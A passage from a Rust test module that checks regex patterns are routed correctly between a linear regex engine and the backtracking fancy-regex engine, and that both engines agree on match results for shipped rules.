                            assert_eq!(
                                linear_matches, fancy_matches,
                                "rule {} on sample {sample:?}",
                                rule.rule_id
                            );
                        }
                    }
                    CompiledRegex::Fancy(_) => fancy_rules += 1,
                }
            }
        }
        eprintln!(
            "linear rules: {linear_rules}, fancy rules: {fancy_rules}, comparisons: {comparisons}"
        );
        assert!(
            linear_rules >= 20,
            "expected most shipped rules on the linear engine, got {linear_rules}"
        );
        assert!(
            fancy_rules > 0,
            "lookaround rules must remain on the backtracking engine"
        );
    }

    #[test]
    fn fancy_only_constructs_stay_on_backtracking_engine() {
        for pattern in [
            r"\<word\>",
            r"a(?=b)c",
            r"(a)\1",
            r"(?<!x)y",
            r"(?:ab|a)++b",
        ] {
            assert!(
                lower_to_regex(pattern).is_none(),
                "{pattern} must not be lowered"
            );
            assert!(
                matches!(
                    compile(pattern, "fancy", 1_000).expect("pattern compiles"),
                    CompiledRegex::Fancy(_)
                ),
                "{pattern} must stay on fancy-regex"
            );
        }
        for pattern in [r"\bword\b", r"\Bword\B", r"^a$", r"(?m)^a$", r"(?s)a.b"] {
            assert!(
                lower_to_regex(pattern).is_some(),
                "{pattern} should lower to the linear engine"
            );
            assert!(
                matches!(
                    compile(pattern, "linear", 1_000).expect("pattern compiles"),
                    CompiledRegex::Linear(_)
                ),
                "{pattern} should use regex"
            );
        }
    }
}
